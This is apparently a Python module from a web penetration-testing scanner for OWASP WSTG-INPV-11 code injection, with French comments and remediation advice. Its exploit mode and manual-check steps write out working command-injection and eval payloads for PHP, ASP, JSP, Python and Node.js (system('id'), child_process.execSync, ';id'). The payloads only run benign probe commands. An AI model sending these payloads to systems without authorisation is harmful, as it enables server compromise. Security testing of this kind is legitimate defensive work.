# modules/inpv/inpv_11.py
"""
WSTG-INPV-11: Testing for Code Injection
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
from typing import List, Dict, Optional
import urllib.parse
import base64

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_INPV_11(BaseModule):
    """
    Module de test pour les injections de code
    Détecte l'exécution de code arbitraire via eval(), include(), etc.
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "Code Injection"
        self.wstg_id = "WSTG-INPV-11"
        self.description = "Test for arbitrary code injection vulnerabilities"

        self.payloads = {
        'php': load_payloads('code_injection_php.txt'),
        'asp': load_payloads('code_injection_asp.txt'),
        'jsp': load_payloads('code_injection_jsp.txt'),
        'python': load_payloads('code_injection_python.txt'),
        'ruby': load_payloads('code_injection_ruby.txt'),
        'nodejs': load_payloads('code_injection_nodejs.txt')
        }

        self.execution_signatures = {
        'php': ['<?php', 'eval()', 'system()', 'exec()', 'shell_exec()', 'passthru()'],
        'asp': ['<%', 'Response.Write', 'Execute', 'Eval'],
        'jsp': ['<%', '<%=', 'out.print', 'Runtime.exec'],
        'python': ['exec(', 'eval(', 'os.system', 'subprocess'],
        'ruby': ['eval(', 'system(', 'exec('],
        'nodejs': ['eval(', 'require(', 'process']
        }

        self.output_signatures = [
        'uid=', 'gid=', 'root:x:', 'drwxr', 'total ',
        'PHP Version', 'Apache', 'nginx', 'Windows',
        'Microsoft', 'Linux', 'Darwin', 'FreeBSD'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des injections de code
        """
        self.logger.info(f" Scan Code Injection sur {self.target}")

        try:
            tech = await self._detect_technology()
            self.logger.info(f" Technologie détectée: {tech}")

            entry_points = await self._find_entry_points()
            self.logger.info(f" {len(entry_points)} points d'entrée")

            for point in entry_points:
                await self._test_code_injection(point, tech)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Exécution de commandes système
        """
        self.logger.info(f" Exploitation Code Injection sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            cmd_output = await self._execute_system_command(vuln)

            if cmd_output:
                vuln.confirmed = True
                vuln.severity = Severity.CRITICAL
                vuln.cvss = 9.8
                vuln.command_output = cmd_output
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)

        return confirmed

    async def _detect_technology(self) -> str:
        """
        Détecte la technologie serveur
        """
        try:
            response, status, headers = await self.http.get(self.target)

            server = headers.get('server', '').lower()
            powered_by = headers.get('x-powered-by', '').lower()

            if 'php' in server or 'php' in powered_by:
                return 'php'
            if 'asp.net' in server or 'asp.net' in powered_by:
                return 'asp'
            if 'java' in server or 'jsp' in powered_by:
                return 'jsp'
            if 'python' in server or 'django' in powered_by:
                return 'python'
            if 'ruby' in server or 'rails' in powered_by:
                return 'ruby'
            if 'node' in server or 'express' in powered_by:
                return 'nodejs'

            if '.php' in self.target:
                return 'php'
            if '.asp' in self.target or '.aspx' in self.target:
                return 'asp'
            if '.jsp' in self.target:
                return 'jsp'
            if '.py' in self.target:
                return 'python'
            if '.rb' in self.target:
                return 'ruby'

        except Exception as e:
            self.logger.debug(f"Erreur détection technologie: {e}")

        return 'unknown'

    async def _find_entry_points(self) -> List[Dict]:
        """
        Trouve les points d'entrée
        """
        entry_points = []

        suspicious_params = ['page', 'file', 'document', 'path', 'include',
        'require', 'template', 'theme', 'view', 'content',
        'module', 'controller', 'action', 'func', 'callback']

        if '?' in self.target:
            base, query = self.target.split('?', 1)
            params = query.split('&')

            for param in params:
                if '=' in param:
                    name, value = param.split('=', 1)
                    if name in suspicious_params:
                        entry_points.append({
                        'url': base,
                        'method': 'GET',
                        'parameter': name,
                        'original_value': value,
                        'type': 'url'
                        })

        try:
            response, status, headers = await self.http.get(self.target)
            forms = self._extract_forms(response)

            for form in forms:
                for field in form['fields']:
                    field_name = field['name'].lower()
                    for suspect in suspicious_params:
                        if suspect in field_name:
                            entry_points.append({
                            'url': form['action'],
                            'method': form['method'],
                            'parameter': field['name'],
                            'type': 'form',
                            'form_data': form
                            })
                            break

        except Exception as e:
            self.logger.debug(f"Erreur crawling: {e}")

        return entry_points

    async def _test_code_injection(self, point: Dict, tech: str):
        """
        Teste un point pour l'injection de code
        """
        url = point['url']
        param = point['parameter']
        method = point.get('method', 'GET')

        if tech in self.payloads:
            payloads = self.payloads[tech]
        else:
            payloads = [
            'system("id")',
            'exec("id")',
            '`id`',
            ';id',
            '|id',
            '||id',
            '&&id'
            ]

        for payload in payloads:
            try:
                encoded_payload = urllib.parse.quote(payload)

                if method.upper() == 'GET':
                    separator = '&' if '?' in url else '?'
                    test_url = f"{url}{separator}{param}={encoded_payload}"
                    response, status, headers = await self.http.get(test_url)
                else:
                    data = {param: payload}
                    response, status, headers = await self.http.post(url, data=data)

                if self._is_code_executed(response, payload):
                    vuln = Vulnerability(
                    id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                    name="Code Injection",
                    description=f"Parameter '{param}' allows code injection",
                    severity=Severity.CRITICAL,
                    cvss=9.5,
                    url=url,
                    parameter=param,
                    method=method,
                    payload=payload,
                    technology=tech,
                    evidence=self._extract_output(response),
                    solution=self._get_solution(),
                    references=[
                    "https://owasp.org/www-community/attacks/Code_Injection",
                    "https://portswigger.net/web-security/code-injection"
                    ]
                    )
                    self.vulnerabilities.append(vuln)
                    break

            except Exception:
                continue

    def _is_code_executed(self, response: str, payload: str) -> bool:
        """
        Vérifie si le code a été exécuté
        """
        response_lower = response.lower()

        for signature in self.output_signatures:
            if signature.lower() in response_lower:
                return True

        error_patterns = [
        'eval()', 'system()', 'exec()',
        'syntax error', 'parse error',
        'unexpected', 'failed to open stream'
        ]

        for pattern in error_patterns:
            if pattern in response:
                return True

        return False

    async def _execute_system_command(self, vuln: Vulnerability) -> Optional[str]:
        """
        Tente d'exécuter une commande système
        """
        url = vuln.url
        param = vuln.parameter
        method = vuln.method
        tech = vuln.technology

        commands = {
        'php': [
        'system("id")',
        'passthru("id")',
        'shell_exec("id")',
        'exec("id", $output); print_r($output);',
        '`id`'
        ],
        'asp': [
        'Response.Write(Server.CreateObject("WScript.Shell").Exec("id").StdOut.ReadAll())',
        'Execute("CreateObject(""WScript.Shell"").Run(""id"",0,True)")'
        ],
        'jsp': [
        'Runtime.getRuntime().exec("id")',
        'Process p = Runtime.getRuntime().exec("id");'
        ],
        'python': [
        '__import__("os").system("id")',
        '__import__("subprocess").check_output("id", shell=True)'
        ],
        'nodejs': [
        'require("child_process").execSync("id").toString()',
        'process.mainModule.require("child_process").execSync("id")'
        ]
        }

        if tech in commands:
            test_commands = commands[tech]
        else:
            test_commands = ['id', 'whoami', 'pwd', 'ls']

        for cmd in test_commands:
            try:
                encoded_cmd = urllib.parse.quote(cmd)

                if method.upper() == 'GET':
                    separator = '&' if '?' in url else '?'
                    test_url = f"{url}{separator}{param}={encoded_cmd}"
                    response, status, headers = await self.http.get(test_url)
                else:
                    data = {param: cmd}
                    response, status, headers = await self.http.post(url, data=data)

                if len(response) > 100:
                    return response[:500]

            except Exception:
                continue

        return None

    def _extract_output(self, response: str) -> str:
        """
        Extrait la sortie de la commande
        """
        lines = response.split('\n')
        output_lines = []

        for line in lines:
            if any(sig in line for sig in self.output_signatures):
                output_lines.append(line.strip())

        if output_lines:
            return '\n'.join(output_lines[:5])
        return response[:200]

    def _extract_forms(self, html: str) -> List[Dict]:
        """
        Extrait les formulaires du HTML
        """
        forms = []

        form_pattern = r'<form.*?</form>'
        input_pattern = r'<input.*?>'

        for form_html in re.findall(form_pattern, html, re.DOTALL | re.IGNORECASE):
            method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.IGNORECASE)
            action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.IGNORECASE)

            fields = []
            for input_html in re.findall(input_pattern, form_html, re.IGNORECASE):
                name_match = re.search(r'name=["\'](.*?)["\']', input_html, re.IGNORECASE)
                type_match = re.search(r'type=["\'](.*?)["\']', input_html, re.IGNORECASE)

                if name_match:
                    fields.append({
                    'name': name_match.group(1),
                    'type': type_match.group(1) if type_match else 'text'
                    })

            forms.append({
            'action': action_match.group(1) if action_match else self.target,
            'method': method_match.group(1).upper() if method_match else 'GET',
            'fields': fields
            })

        return forms

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        return {
        'title': f"Vérification manuelle Code Injection sur {vuln.parameter}",
        'steps': [
        f"1. Accédez à: {vuln.url}",
        f"2. Dans le paramètre {vuln.parameter}, injectez: ;id",
        "3. Si l'UID apparaît, l'injection fonctionne",
        "4. Testez aussi: |id",
        "5. Pour PHP: system('id')",
        "6. Pour Python: __import__('os').system('id')"
        ],
        'risk': "Exécution de code arbitraire, RCE, compromission totale",
        'impact': "Prise de contrôle du serveur, exfiltration de données"
        }

    def _get_solution(self) -> str:
        return """
        Pour corriger les injections de code:

        1. Ne jamais utiliser eval(), system(), exec() avec des entrées utilisateur

        2. Validation stricte:
        - Liste blanche des valeurs autorisées
        - Types stricts (int, float, etc.)
        - Rejeter les caractères spéciaux: ; | & ` $ ( ) { }

        3. Utiliser des fonctions sécurisées:
        - escapeshellarg(), escapeshellcmd() pour les commandes shell
        - Paramètres typés dans les appels système

        4. Principe du moindre privilège:
        - L'application doit tourner avec un utilisateur non privilégié
        - Chroot ou conteneurisation

        5. WAF/Règles:
        - Bloquer les patterns d'injection de commandes
        - Détecter les appels à system(), exec()
        """
